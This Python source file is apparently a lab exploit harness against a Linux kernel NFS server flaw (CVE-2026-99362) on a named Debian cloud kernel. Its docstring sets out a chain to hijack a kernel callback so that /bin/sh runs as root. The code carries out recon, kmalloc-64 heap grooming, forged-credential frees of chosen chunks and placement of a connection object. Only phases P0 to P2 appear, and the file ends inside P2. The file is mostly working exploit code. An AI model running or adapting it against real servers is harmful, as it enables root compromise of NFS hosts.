#!/usr/bin/env python3
"""chain_fable.py -- EMPIRICAL end-to-end of the A/S/T end-game against
CVE-2026-99362 on 5.10.0-46-cloud-amd64 (lab instance 2, port 2224).

Goal: ONE nfsd4_conn A on its own transport (singleton xpt_users), with its
two kmalloc-64 neighbours S = A+0x40 and T = A+0x80 reclaimed by attacker
data, whose callback is replaced by call_usermodehelper_exec_work, triggered
by closing that one socket -> /bin/sh -c '<cmd>' runs as root.

Everything here is measured twice: through the NFS protocol (what an attacker
sees) and from ground truth in /proc/kcore + /proc/kallsyms (the oracle; the
oracle-free variant comes later).  Lab instrument: root on the disposable VM.

Phases (--phase N stops after phase N):

  P0 recon     kallsyms, KASLR slide, "/bin/sh" rodata, control socket,
               carrier session, RECLAIM_COMPLETE, export file handle
  P1 bait      build a kmalloc-64 page out of 14-gid group_infos
               (mountd without --manage-gids), pick three consecutive live
               chunks A (=G6), S (=G7), T (=G8) of the longest run
  P2 anchor    free A only (forged slot of a vehicle session, one-op
               DESTROY_SESSION); EXCHANGE_ID on a fresh socket X; then ONE
               CREATE_SESSION on X so the single nfsd4_conn lands at A;
               verify singleton xpt_users (next == prev == xp+0x1e0)
  P3 swap      free T, S, A (one vehicle, three forged slots: free order is
               T, S, A => LIFO allocation order A, S, T); reclaim with 64-byte
               OPEN owner names (layout_A / layout_S / layout_T) and repair
               any position that did not get its layout
  P4 trigger   close ONLY socket X, verify the proof file (uid=0), dmesg and
               the post state in kcore

Offsets (5.10.0-46-cloud-amd64, no RANDSTRUCT):

  struct nfsd4_conn            A+0x00 cn_persession  (list_head)
                               A+0x10 cn_xprt
                               A+0x18 cn_xpt_user.list.next   (u)
                               A+0x20 cn_xpt_user.list.prev
                               A+0x28 cn_xpt_user.callback -> cb(u)
                               A+0x30 cn_session (free: stamped)
                               A+0x38 cn_flags   (== sub_info->complete: 0)
  call_xpt_users(): u = xpt_users.next ; __list_del_entry_valid(u) ;
                    cb = *(u+0x10) ; list_del_init(u) ; cb(u)
  call_usermodehelper_exec_work(work = u = A+0x18):
                    sub_info = u
                    SI_PATH/SI_ARGV/SI_ENVP/SI_WAIT/SI_INIT/SI_CLEANUP/SI_DATA
                    at u+0x28/0x30/0x38/0x40/0x48/0x50/0x58
                    = S+0x00/0x08/0x10/0x18/0x20/0x28/0x30
                    wait=0 -> kernel_thread(call_usermodehelper_exec_async, u)
                    async: init==NULL, commit_creds(root),
                           kernel_execve(path, argv, envp)
"""
import argparse
import json
import os
import struct
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

from kcore import KCore                  # noqa: E402
import nfs2root_final as F               # noqa: E402

CHUNK = 0x40
SLOT = 0x60
CN = 0x40
SE_CLIENT, SE_CONNS, SE_SLOTS, SE_SIZE = 0x30, 0x98, 0xB0, 176
XPT_USERS = 0x1E0
KTEXT = 0xFFFF_FFFF_8100_0000
OFF_CUMH, OFF_SH = 0x9CDC0, 0x10753D1
MODLO, MODHI = 0xFFFF_FFFF_C000_0000, 0xFFFF_FFFF_F000_0000
HLO, HHI = 0xFFFF_8000_0000_0000, 0xFFFF_C900_0000_0000
KMALLOC = (8, 16, 32, 64, 96, 128, 192, 256, 512, 1024, 2048, 4096)
OP_RECLAIM_COMPLETE = 58
RO_IDT = 0xFFFFFE0000000000
GROUP_INFO = RO_IDT + 8


def kl(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def canon(p):
    return HLO <= p < HHI


def swab(x):
    return int.from_bytes(x.to_bytes(8, "little"), "big")


def kcname(cls):
    """sysfs / struct kmem_cache name of the kmalloc-N cache holding a
    cls-byte object (>= 1024 the names are 1k/2k/4k/8k)."""
    if cls >= 1024:
        return "kmalloc-%dk" % (cls // 1024)
    return "kmalloc-%d" % cls


class Log:
    def __init__(self, path):
        self.fh = open(path, "a", buffering=1) if path else None

    def __call__(self, fmt, *a):
        s = fmt % a if a else fmt
        print(s, flush=True)
        if self.fh:
            self.fh.write(s + "\n")


class Slab:
    """Find a kmalloc cache's slab pages through struct page (kcore only)."""

    def __init__(self, kc):
        self.kc = kc
        self.sym = {}
        for line in open("/proc/kallsyms"):
            p = line.split()
            if len(p) >= 3:
                self.sym[p[2]] = int(p[0], 16)
        self.vmemmap = kl(kc.read(self.sym["vmemmap_base"], 8), 0)
        self.pageoff = kl(kc.read(self.sym["page_offset_base"], 8), 0)
        self.kcaches = self.sym["kmalloc_caches"]
        mt = 0
        for line in open("/proc/meminfo"):
            if line.startswith("MemTotal"):
                mt = int(line.split()[1]) * 1024
        self.max_pfn = int(mt / 4096 * 1.08) + 0x4000
        self._cache = {}
        self._pages = {}

    def read(self, addr, n):
        out = []
        while n > 0:
            for lo, hi, off in self.kc.segs:
                if lo <= addr < hi:
                    take = min(n, hi - addr)
                    self.kc.f.seek(off + (addr - lo))
                    out.append(self.kc.f.read(take))
                    addr += take
                    n -= take
                    break
            else:
                nxt = [s[0] for s in self.kc.segs if s[0] > addr]
                if not nxt:
                    raise ValueError("unmapped %#x" % addr)
                take = min(n, min(nxt) - addr)
                out.append(b"\0" * take)
                addr += take
                n -= take
        return b"".join(out)

    def cache(self, name):
        if name in self._cache:
            return self._cache[name]
        found = None
        for t in range(3):
            for i in range(0, 26):
                try:
                    p = kl(self.kc.read(self.kcaches + (t * 32 + i) * 8, 8), 0)
                except ValueError:
                    continue
                if not p or not canon(p):
                    continue
                hdr = self.kc.read(p, 0x100)
                for off in range(0, 0xF8, 8):
                    q = kl(hdr, off)
                    if 0xffffffff80000000 <= q < 0xfffffffff0000000:
                        try:
                            s = self.kc.read(q, 24).split(b"\0")[0]
                        except ValueError:
                            continue
                        if s == name.encode():
                            found = p
                            break
                if found:
                    break
            if found:
                break
        self._cache[name] = found
        return found

    def pages(self, name):
        if name in self._pages:
            return self._pages[name]
        c = self.cache(name)
        out = []
        if c:
            PG_slab = 1 << 9
            step = (1 << 22) // 64
            for start in range(0, self.max_pfn, step):
                n = min(step, self.max_pfn - start)
                try:
                    blob = self.read(self.vmemmap + start * 64, n * 64)
                except ValueError:
                    continue
                for k in range(n):
                    if not (kl(blob, k * 64) & PG_slab):
                        continue
                    if kl(blob, k * 64 + 0x18) != c:
                        continue
                    pfn = start + k
                    out.append((pfn, self.pageoff + pfn * 0x1000))
        self._pages[name] = out
        return out

    def forget(self):
        self._pages = {}

    def params(self, name):
        base = "/sys/kernel/slab/%s" % name

        def rd(f, d=0):
            try:
                return int(open(os.path.join(base, f)).read().split()[0])
            except Exception:
                return d
        return dict(size=rd("object_size", 0), objs=rd("objs_per_slab", 0),
                    order=rd("order", 0))


class Chain:
    # ------------------------------------------------------------------ init
    def __init__(self, a):
        self.a = a
        self.log = Log(a.log)
        self.kc = KCore()
        self.slab = Slab(self.kc)
        self.socks = []
        self.rep = dict(phase={}, findings=[], risks=[], evidence={})
        self.payloads = {}          # 64 bytes -> kind of every OPEN name sent
        self.free_snap = {}         # addr -> the 64 bytes right after our kfree
        self.rnd = None
        self.uidc = 1000
        self.csa = {}               # per-client CREATE_SESSION seqid
        self.car_seq = 0
        self.open_seq = 0
        self.phase_reached = 0

    def kread(self, addr, n):
        return self.slab.read(addr, n)

    def hexdump(self, addr, n, what=""):
        try:
            data = self.kread(addr, n)
        except ValueError as e:
            self.log("    [kcore] %#x unreadable (%s)" % (addr, e))
            return None
        self.log("    [kcore] %s %#x:" % (what, addr))
        for i in range(0, len(data), 16):
            c = data[i:i + 16]
            self.log("      +%03x  %-47s %s" % (
                i, " ".join("%02x" % b for b in c),
                "".join(chr(b) if 32 <= b < 127 else "." for b in c)))
        return data

    # ----------------------------------------------------------- structures
    def gi_facts(self, p, ng=14):
        """Liveness of a kmalloc-64 group_info built from 14 gids."""
        if not canon(p) or p % 8:
            return None
        try:
            raw = self.kread(p, 8 + 4 * ng)
        except ValueError:
            return None
        usage, n = struct.unpack_from("<iI", raw, 0)
        if n != ng or not (1 <= usage <= 0xFFFF):
            return None
        gids = struct.unpack_from("<%dI" % ng, raw, 8)
        g0 = gids[0]
        if g0 < 100 or (g0 - 100) % ng:
            return None
        for k in range(ng):
            if gids[k] != g0 + k:
                return None
        return usage, (g0 - 100) // ng, gids

    def slot(self, addr):
        raw = self.kread(addr, SLOT)
        return dict(addr=addr, seqid=k32(raw, 0), status=k32(raw, 4),
                    uid=k32(raw, 8), gid=k32(raw, 12), gi=kl(raw, 0x10),
                    flavor=k32(raw, 0x18), rawp=kl(raw, 0x20),
                    prin=kl(raw, 0x28), targ=kl(raw, 0x30), gss=kl(raw, 0x38),
                    datalen=k32(raw, 0x40),
                    opcnt=struct.unpack_from("<H", raw, 0x44)[0],
                    flags=raw[0x46])

    def conn(self, addr, quiet=False):
        try:
            raw = self.kread(addr, CN)
        except ValueError:
            return None
        xp, ses, cb = kl(raw, 0x10), kl(raw, 0x30), kl(raw, 0x28)
        if not (canon(xp) and canon(ses)):
            return None
        if not (MODLO <= cb < MODHI):
            return None
        if raw[0x38] > 3:
            return None
        return dict(addr=addr, xp=xp, ses=ses, cb=cb, flags=raw[0x38],
                    pers=kl(raw, 0), persp=kl(raw, 8),
                    user_n=kl(raw, 0x18), user_p=kl(raw, 0x20))

    # ------------------------------------------------------------- NFS glue
    def new_sock(self):
        nf = F.NFS(self.a.host, self.a.port)
        self.socks.append(nf)
        return nf

    def call(self, nf, ops, tag=b"", flavor=F.AUTH_NULL):
        return nf.call(F.compound(tag, ops), flavor)

    def car_seqid(self):
        self.car_seq += 1
        return self.car_seq

    def exchange_id(self, nf):
        r = self.call(nf, [F.p32(F.OP_EXCHANGE_ID)
                           + F.p64(int.from_bytes(os.urandom(8), "big"))
                           + F.opaque(b"cf-" + os.urandom(6).hex().encode())
                           + F.p32(0) + F.p32(0) + F.p32(0)])
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("EXCHANGE_ID failed (%s)" % st)
        return struct.unpack_from(">Q", r, ops[0][2])[0]

    def create_session_for(self, nf, clid, slots, cached=F.CACHED):
        self.csa[clid] = self.csa.get(clid, 0) + 1
        r = self.call(nf, [F.create_session(clid, self.csa[clid], cached, slots)])
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) failed: %s" % (slots, st))
        sid = r[ops[0][2]:ops[0][2] + 16]
        return sid, struct.unpack_from(">I", r, ops[0][2] + 44)[0]

    def create_session(self, nf, slots):
        return self.create_session_for(nf, self.clid, slots)

    def prime(self, nf, sid, nslots, uid_base, ngids, gid_base, seqid=1):
        bad = 0
        for i in range(nslots):
            F.CRED[0] = (uid_base + i,
                         [gid_base + ngids * i + k for k in range(ngids)],
                         ("c%03x" % i).encode())
            r = self.call(nf, [F.sequence(sid, seqid, 1, i)], flavor=F.AUTH_UNIX)
            if r is None or F.walk(r)[0] != 0:
                bad += 1
        F.CRED[0] = None
        return bad

    def open_name(self, name):
        """OPEN(CLAIM_FH|NOCREATE) with a 64-byte owner name.

        AUTH_UNIX uid 0 with ZERO supplementary gids keeps the request cred in
        kmalloc-8, so the only kmalloc-64 allocation of the request is the
        owner name (kmemdup(len) in alloc_stateowner()).
        """
        self.open_seq += 1
        F.CRED[0] = (0, [], b"cf")
        try:
            return F.walk(self.call(self.opensess,
                                    [F.sequence(self.opensid, self.open_seq, 0, 0),
                                     F.p32(F.OP_PUTFH) + F.opaque(self.fh),
                                     F.open_fh(self.clid, name)],
                                    flavor=F.AUTH_UNIX))[0]
        finally:
            F.CRED[0] = None

    def seq_store(self, sid, slotidx, seqid, tag):
        return F.walk(self.call(self.nf, [F.sequence(sid, seqid, 1, slotidx)],
                                tag=tag))[0]

    def destroy_sync(self, sid):
        """ONE-OP compound [DESTROY_SESSION(sid)]: no SEQUENCE in front, so the
        slot/cred free path runs synchronously in this request's context."""
        return F.walk(self.call(self.nf, [F.p32(F.OP_DESTROY) + sid],
                                flavor=F.AUTH_NULL))[0]

    def destroy_seq(self, sid):
        return F.walk(self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                          F.p32(F.OP_DESTROY) + sid]))[0]

    def forge_tag(self, principal, uid=0x12345678, targ=0):
        """64-byte tag -> dest+7 .. dest+0x46 (the next slot's svc_cred,
        sl_datalen, sl_opcnt, sl_flags).  cr_group_info MUST stay 0 (a RO
        IDT page there oopses in put_group_info)."""
        t = bytearray(64)
        struct.pack_into("<I", t, 1 + 0x00, uid)         # cr_uid
        struct.pack_into("<I", t, 1 + 0x04, 0)           # cr_gid
        struct.pack_into("<Q", t, 1 + 0x08, 0)           # cr_group_info = 0
        struct.pack_into("<I", t, 1 + 0x10, 0)           # cr_flavor
        struct.pack_into("<Q", t, 1 + 0x18, 0)           # cr_raw_principal
        struct.pack_into("<Q", t, 1 + 0x20, principal)   # cr_principal
        struct.pack_into("<Q", t, 1 + 0x28, targ)        # cr_targ_princ
        struct.pack_into("<Q", t, 1 + 0x30, 0)           # cr_gss_mech
        struct.pack_into("<I", t, 57, 0)                 # sl_datalen
        struct.pack_into("<H", t, 61, 1)                 # sl_opcnt
        t[63] = 0x02 | 0x04 | 0x08                       # CACHETHIS|INIT|CACHED
        return bytes(t)

    # ------------------------------------------------- kernel ground truth
    def find_session(self, sid_bytes, nslots):
        size = SE_SIZE + 8 * nslots
        cls = next(k for k in KMALLOC if k >= size)
        name = kcname(cls)
        pr = self.slab.params(name)
        span = min(pr['objs'] * pr['size'], 1 << 16) if pr['objs'] else 4096
        for attempt in (0, 1):
            pages = self.slab.pages(name)
            for pfn, va in pages:
                img = self.kread(va, span)
                for off in range(0, span, cls):
                    if sid_bytes not in img[off:off + cls]:
                        continue
                    arr = struct.unpack_from("<%dQ" % nslots, img, off + SE_SLOTS)
                    if sum(1 for p in arr if canon(p)) < nslots:
                        continue
                    if not all(((p & 0xfff) % SLOT) == 0 for p in arr):
                        continue
                    return va + off, list(arr)
            self.slab.forget()
        return None, None

    def slot_facts(self, slots):
        return [self.slot(p) for p in slots]

    # ------------------------------------------------------------------ P0
    def p0_recon(self):
        L = self.log
        sym = self.slab.sym
        text = sym.get("_text")
        if not text:
            raise RuntimeError("no _text in /proc/kallsyms (kptr_restrict?)")
        self.slide = text - KTEXT
        self.ktext = text
        k = sym.get("call_usermodehelper_exec_work")
        L("P0| _text=%#x slide=%#x call_usermodehelper_exec_work=%#x (kallsyms) "
          "expected %#x" % (text, self.slide, k or 0, text + OFF_CUMH))
        self.rep['evidence']['slide'] = "%#x" % self.slide
        self.rep['evidence']['_text'] = "%#x" % text
        if k is None:
            k = text + OFF_CUMH
            L("P0| [!] symbol missing from kallsyms, using _text+%#x" % OFF_CUMH)
        elif k != text + OFF_CUMH:
            L("P0| [!] kallsyms %#x != _text+%#x, using kallsyms"
              % (k, OFF_CUMH))
        self.cumh = k
        self.rep['evidence']['call_usermodehelper_exec_work'] = "%#x" % k
        code = self.kread(k, 8)
        L("P0| code at cumh: %s" % " ".join("%02x" % b for b in code))
        if code[0] not in (0x55, 0x53, 0x41, 0x48, 0x0f, 0xf3):
            L("P0| [!] cumh does not look like a function entry")
        # "/bin/sh" in rodata
        sh = text + OFF_SH
        try:
            s = self.kread(sh, 9)
        except ValueError:
            s = b""
        L("P0| rodata %#x: %r %s" % (sh, s, "OK" if s[:8] == b"/bin/sh\0" else "MISMATCH"))
        if s[:8] != b"/bin/sh\0":
            L("P0| [!] /bin/sh string not at _text+%#x; will place it in T" % OFF_SH)
            self.sh = 0
        else:
            self.sh = sh
            self.rep['evidence']['/bin/sh'] = "%#x" % sh

        self.nf = self.new_sock()                   # control socket
        self.clid = self.exchange_id(self.nf)
        self.carrier, _ = self.create_session(self.nf, 4)
        L("P0| client %016x carrier session %s (control socket)"
          % (self.clid, self.carrier.hex()))
        st = F.walk(self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                        F.p32(OP_RECLAIM_COMPLETE) + F.p32(0)]))[0]
        L("P0| RECLAIM_COMPLETE st=%s" % st)
        if st != 0:
            raise RuntimeError("RECLAIM_COMPLETE failed: %s" % st)
        r = self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                F.p32(F.OP_PUTROOTFH)]
                      + [F.p32(F.OP_LOOKUP) + F.opaque(x) for x in F.EXPORT]
                      + [F.p32(F.OP_GETFH)], flavor=F.AUTH_UNIX)
        st, ops = F.walk(r)
        self.dirfh = next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                           if n == F.OP_GETFH and not s), None)
        if not self.dirfh:
            raise RuntimeError("export dir not found")
        self.fh = None
        for name in (b"LISEZMOI.txt", b"r"):
            r = self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                    F.p32(F.OP_PUTFH) + F.opaque(self.dirfh),
                                    F.p32(F.OP_LOOKUP) + F.opaque(name),
                                    F.p32(F.OP_GETFH)], flavor=F.AUTH_UNIX)
            st, ops = F.walk(r)
            self.fh = next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                            if n == F.OP_GETFH and not s), None)
            if self.fh:
                break
        if not self.fh:
            raise RuntimeError("no file handle in the export")
        # OPEN spray must work; use dedicated session so the carrier stays clean
        self.opensess = self.nf
        self.opensid, _ = self.create_session(self.nf, 4)
        nm = b"p0-" + os.urandom(8).hex().encode()   # 19 bytes -> kmalloc-32
        st = self.open_name(nm)
        L("P0| OPEN sanity st=%s (opensid %s, fh %s)"
          % (st, self.opensid.hex(), self.fh.hex()))
        if st != 0:
            raise RuntimeError("OPEN does not work: %s" % st)
        self.rep['phase'][0] = dict(clid="%016x" % self.clid,
                                    carrier=self.carrier.hex(),
                                    opensid=self.opensid.hex(), open_st=st)

    # ------------------------------------------------------------------ P1
    def p1_bait(self):
        L = self.log
        a = self.a
        vsid, maxreqs = self.create_session(self.nf, a.slots)
        nprime = min(a.slots, maxreqs)
        self.uidc = a.uid1
        bad = self.prime(self.nf, vsid, nprime, a.uid1, 14, 100)
        L("P1| victim session %s slots=%d maxreqs=%d primed=%d fail=%d"
          % (vsid.hex(), a.slots, maxreqs, nprime, bad))
        self.uidc += nprime
        self.slab.forget()
        self.vsess, slots = self.find_session(vsid, nprime)
        if not self.vsess:
            raise RuntimeError("victim session not found in kcore")
        facts = self.slot_facts(slots)
        live = [f for f in facts if self.gi_facts(f['gi'])]
        L("P1| session @ %#x ; %d slots ; %d carry a live 14-gid group_info"
          % (self.vsess, len(facts), len(live)))
        if len(live) < 3:
            raise RuntimeError("the 14-gid bait does not work (%d/<3 live "
                               "group_infos): is rpc.mountd still running with "
                               "--manage-gids?" % len(live))
        pages = {}
        for f in live:
            pages.setdefault(f['gi'] & ~0xfff, []).append(f['gi'])
        best = None
        for page in sorted(pages):
            hits = {}
            for c in range(64):
                s = self.gi_facts(page + c * CHUNK)
                if s:
                    hits[c] = s
            run, cur = [], []
            for c in range(65):
                if c in hits:
                    cur.append(c)
                else:
                    if len(cur) > len(run):
                        run = cur
                    cur = []
            L("P1| kmalloc-64 page %#x: %d/64 chunks are live 14-gid group_infos,"
              " longest run %d" % (page, len(hits), len(run)))
            if best is None or len(run) > len(best[2]):
                best = (page, hits, run)
        page, hits, run = best
        if len(run) < 3:
            raise RuntimeError("no run of 3 consecutive gid chunks (max %d)"
                               % len(run))
        owner = {f['gi']: i for i, f in enumerate(facts)}
        # Three consecutive chunks A, S=A+0x40, T=A+0x80.  Prefer a window
        # whose chunks are all referenced by THIS victim session's slots: then
        # their owner is known (a session we keep alive and never re-store),
        # so nothing can put_group_info() them behind our back.
        pick = run[-3:]
        for k in range(len(run) - 3, -1, -1):
            w = run[k:k + 3]
            if all((page + c * CHUNK) in owner for c in w):
                pick = w
                break
        self.A = page + pick[0] * CHUNK
        self.S = self.A + CHUNK
        self.T = self.A + 2 * CHUNK
        self.pick_idx = pick
        L("P1| page %#x, run of %d chunks (idx %d..%d)" % (page, len(run),
                                                           run[0], run[-1]))
        L("P1| chosen A=%#x (chunk %d) S=%#x T=%#x ; slot owners %s"
          % (self.A, pick[0], self.S, self.T,
             [owner.get(x) for x in (self.A, self.S, self.T)]))
        for g in (self.A, self.S, self.T):
            s = self.gi_facts(g)
            L("P1|   %#x usage=%s gid_index=%s" % (g, s[0], s[1]))
        self.rep['phase'][1] = dict(vsid=vsid.hex(), session="%#x" % self.vsess,
                                    live=len(live), page="%#x" % page,
                                    run=len(run),
                                    A="%#x" % self.A, S="%#x" % self.S,
                                    T="%#x" % self.T)

    # ---------------------------------------------------- vehicle machinery
    @staticmethod
    def pick_pairs(cand, n):
        """n disjoint (dst, src, dst_idx) pairs, ordered by ascending dst index
        (= the order free_session_slots frees them in)."""
        chosen, used = [], set()
        for d, j0, di in sorted(cand, key=lambda x: x[2]):
            if j0 in used or di in used:
                continue
            used.add(j0)
            used.add(di)
            chosen.append((d, j0, di))
            if len(chosen) == n:
                break
        return chosen

    def build_vehicle(self, tag, need=1, sizes=(12, 16, 24, 8)):
        """A session with at least `need` disjoint forgeable slot pairs.

        Consecutive slots of one session are not always physically adjacent
        (SLUB freelist randomisation, page boundaries), so try a few session
        sizes and keep the first that has enough pairs."""
        best = None
        for slots in sizes:
            veh = self._vehicle_once(tag, slots)
            if len(self.pick_pairs(veh['cand'], need)) >= need:
                return veh
            if best is None or len(veh['cand']) > len(best['cand']):
                best = veh
        return best

    def _vehicle_once(self, tag, slots=12):
        L = self.log
        sid, maxreqs = self.create_session(self.nf, slots)
        nprime = min(slots, maxreqs)
        bad = self.prime(self.nf, sid, nprime, self.uidc, 0, 0)
        self.uidc += nprime
        L("%s| vehicle %s slots=%d primed=%d (0-gid creds => kmalloc-8, no "
          "kmalloc-64 noise) fail=%d" % (tag, sid.hex(), nprime, nprime, bad))
        self.slab.forget()
        ses, sl = self.find_session(sid, nprime)
        if not ses:
            raise RuntimeError("%s: session not found in kcore" % tag)
        facts = self.slot_facts(sl)
        by_addr = {f['addr']: i for i, f in enumerate(facts)}
        cand = []
        for j0, f in enumerate(facts):
            d = f['addr'] + SLOT
            if d in by_addr:                 # target slot is LIVE (not free)
                cand.append((d, j0, by_addr[d]))
        cand.sort()
        L("%s| session @ %#x ; %d/%d forgeable (src->dest) slot pairs"
          % (tag, ses, len(cand), len(facts)))
        if not cand:
            L("%s| no forgeable slot pair in this session (retrying with "
              "another size)" % tag)
        return dict(sid=sid, ses=ses, facts=facts, by_addr=by_addr, cand=cand)

    def safe_check(self, veh, tag, forged_idx):
        L = self.log
        bad = []
        for i, f in enumerate(veh['facts']):
            try:
                sl = self.slot(f['addr'])
            except ValueError:
                bad.append((i, "unreadable"))
                continue
            if i not in forged_idx:
                if sl['gi'] != 0:
                    try:
                        usage, ng = struct.unpack_from("<iI",
                                                      self.kread(sl['gi'], 8), 0)
                    except ValueError:
                        usage, ng = -1, -1
                    if not (1 <= usage <= 0x1000) or ng != 0:
                        bad.append((i, "gi=%#x usage/ngroups=%d/%d"
                                    % (sl['gi'], usage, ng)))
                if sl['rawp'] or sl['targ'] or sl['gss']:
                    bad.append((i, "rawp/targ/gss != 0"))
                if sl['prin'] and not canon(sl['prin']):
                    bad.append((i, "prin=%#x" % sl['prin']))
                if sl['flags'] & 0x01:
                    bad.append((i, "slot INUSE"))
        if bad:
            for b in bad[:12]:
                L("%s| UNSAFE slot[%s]: %s" % (tag, b[0], b[1]))
            self.rep['risks'].append("%s: %d unsafe slots" % (tag, len(bad)))
            return False
        L("%s| safe_check: all %d non-forged slot creds are free-path safe"
          % (tag, len(veh['facts'])))
        return True

    def forge_principals(self, veh, principals, tag):
        """Plant cr_principal = principals[k] in the k-th destination index.

        free_session_slots() frees ascending slot index and the SLUB per-cpu
        freelist is LIFO: the destination with the LOWEST index must carry the
        HIGHEST address, so the caller passes principals in DESCENDING address
        order and the following allocations ascend."""
        L = self.log
        chosen = self.pick_pairs(veh['cand'], len(principals))
        if len(chosen) < len(principals):
            raise RuntimeError("%s: only %d disjoint slot pairs, need %d"
                               % (tag, len(chosen), len(principals)))
        plan = []
        for (d, j0, di), prin in zip(chosen, principals):
            plan.append(dict(dst_addr=d, dst_idx=di, src_idx=j0,
                             src_addr=veh['facts'][j0]['addr'], principal=prin,
                             seqid=veh['facts'][j0]['seqid'] + 1))
        for w in plan:
            st = self.seq_store(veh['sid'], w['src_idx'], w['seqid'],
                                self.forge_tag(w['principal']))
            now = self.slot(w['dst_addr'])
            w['ok'] = (st == 0 and now['gi'] == 0
                       and now['prin'] == w['principal']
                       and now['uid'] == 0x12345678)
            L("%s| forge src slot[%d]@%#x -> dst slot[%d]@%#x cr_principal=%#x"
              " st=%s verify=%s"
              % (tag, w['src_idx'], w['src_addr'], w['dst_idx'], w['dst_addr'],
                 w['principal'], st, "OK" if w['ok'] else "MISMATCH"))
        return plan

    def free_chunks(self, addrs, tag, slots=12):
        """Free `addrs` through one vehicle session; returns plan or None."""
        L = self.log
        veh = self.build_vehicle(tag, need=len(addrs))
        plan = self.forge_principals(veh, addrs, tag)
        if not all(w['ok'] for w in plan):
            raise RuntimeError("%s: forge verification failed" % tag)
        touched = set(w['dst_idx'] for w in plan) | set(w['src_idx'] for w in plan)
        if not self.safe_check(veh, tag, touched):
            raise RuntimeError("%s: unsafe to destroy the vehicle" % tag)
        before = {x: self.kread(x, CHUNK) for x in addrs}
        st = self.destroy_sync(veh['sid'])
        L("%s| DESTROY_SESSION (one-op) -> %s ; free order %s"
          % (tag, "none" if st is None else st,
             " ".join("%#x" % x for x in addrs)))
        time.sleep(0.05)
        for x in addrs:
            now = self.kread(x, CHUNK)
            self.free_snap[x] = now
            ch = [i for i in range(CHUNK) if before[x][i] != now[i]]
            L("%s|   %#x: %d bytes changed%s %s"
              % (tag, x, len(ch),
                 "" if not ch else " at %s" % (ch if len(ch) <= 8
                                               else "%d..%d" % (ch[0], ch[-1])),
                 "(freed)" if ch else "(UNCHANGED - not freed?)"))
        return plan

    # ------------------------------------------------------------------ P2
    def page_conns(self, page):
        """conns visible in one kmalloc-64 page, with their list links."""
        out = []
        for c in range(64):
            a = page + c * CHUNK
            cc = self.conn(a)
            if not cc:
                continue
            try:
                hh = self.kread(cc['xp'] + XPT_USERS, 16)
            except ValueError:
                continue
            cc['nx'], cc['pr'] = kl(hh, 0), kl(hh, 8)
            cc['singleton'] = cc['nx'] == cc['pr'] == a + 0x18
            out.append(cc)
        return out

    def p2_anchor(self):
        """Free A, then hand it to exactly one nfsd4_conn.

        Which slab page the allocator takes is not decidable from the
        protocol, so we do what an attacker does: one fresh socket, one
        EXCHANGE_ID + one CREATE_SESSION (=> exactly one conn per transport,
        hence a singleton xpt_users), repeated until the conn lands on the
        chunk we freed (kcore tells us).  The first allocation from our page
        takes A, because our kfree left A at the head of that page's freelist.
        """
        L = self.log
        A = self.A
        tag = "P2F"
        veh = self.build_vehicle(tag, need=1)
        plan = self.forge_principals(veh, [A], tag)
        if not plan or not plan[0]['ok']:
            raise RuntimeError("cannot forge the free of A")
        touched = {plan[0]['dst_idx'], plan[0]['src_idx']}
        if not self.safe_check(veh, tag, touched):
            raise RuntimeError("unsafe vehicle")
        before = self.kread(A, CHUNK)
        st = self.destroy_sync(veh['sid'])
        after = self.kread(A, CHUNK)
        if after == before:
            raise RuntimeError("A was not freed by the DESTROY")
        freep = after[0x20:0x28]
        L("%s| DESTROY (one-op) -> %s ; A=%#x freed, freepointer bytes "
          "at +0x20: %s" % (tag, "none" if st is None else st, A, freep.hex()))
        self.rep['phase']['A_freed'] = dict(addr="%#x" % A, freep=freep.hex())

        for k in range(self.a.conns2):
            x = self.new_sock()
            clid_x = self.exchange_id(x)
            sid_x, _ = self.create_session_for(x, clid_x, 1)
            c = self.conn(A)
            if not c:
                cur = self.kread(A, CHUNK)
                if cur[0x20:0x28] != freep:
                    L("P2| [!] A was consumed by a non-conn allocation after "
                      "%d socket(s): %s" % (k + 1, cur[:16].hex()))
                    self.hexdump(A, CHUNK, "A")
                    raise RuntimeError("A taken by a non-conn allocation")
                continue
            head = c['xp'] + XPT_USERS
            h = self.kread(head, 16)
            nx, pr = kl(h, 0), kl(h, 8)
            L("P2| conn landed at A=%#x after %d single-conn socket(s)"
              % (A, k + 1))
            L("P2|   xp=%#x ses=%#x cb=%#x flags=%d pers=%#x/%#x"
              % (c['xp'], c['ses'], c['cb'], c['flags'], c['pers'], c['persp']))
            L("P2|   xpt_users head %#x: next=%#x prev=%#x (A+0x18=%#x)"
              % (head, nx, pr, A + 0x18))
            singleton = (nx == pr == A + 0x18)
            L("P2|   singleton xpt_users (next == prev == A+0x18): %s"
              % singleton)
            for nm, g in (("S", self.S), ("T", self.T)):
                f = self.gi_facts(g)
                L("P2|   %s=%#x still a live 14-gid group_info: %s (usage=%s, "
                  "gid_index=%s)" % (nm, g, bool(f), f[0] if f else None,
                                     f[1] if f else None))
            self.rep['phase'][2] = dict(
                sockets=k + 1, x_client="%016x" % clid_x, x_sid=sid_x.hex(),
                A="%#x" % A, xp="%#x" % c['xp'], ses="%#x" % c['ses'],
                cb="%#x" % c['cb'], head="%#x" % head,
                next="%#x" % nx, prev="%#x" % pr, singleton=bool(singleton),
                S_live=bool(self.gi_facts(self.S)),
                T_live=bool(self.gi_facts(self.T)))
            if not singleton:
                raise RuntimeError("A is a conn but not a singleton xpt_users")
            if not self.gi_facts(self.S) or not self.gi_facts(self.T):
                raise RuntimeError("S/T are not live group_infos any more")
            self.x = x
            self.x_sid = sid_x
            self.head = head
            return
        self.hexdump(A, CHUNK, "A (still free?)")
        for cc in self.page_conns(A & ~0xfff):
            L("P2|   page conn %#x xp=%#x ses=%#x singleton=%s"
              % (cc['addr'], cc['xp'], cc['ses'], cc['singleton']))
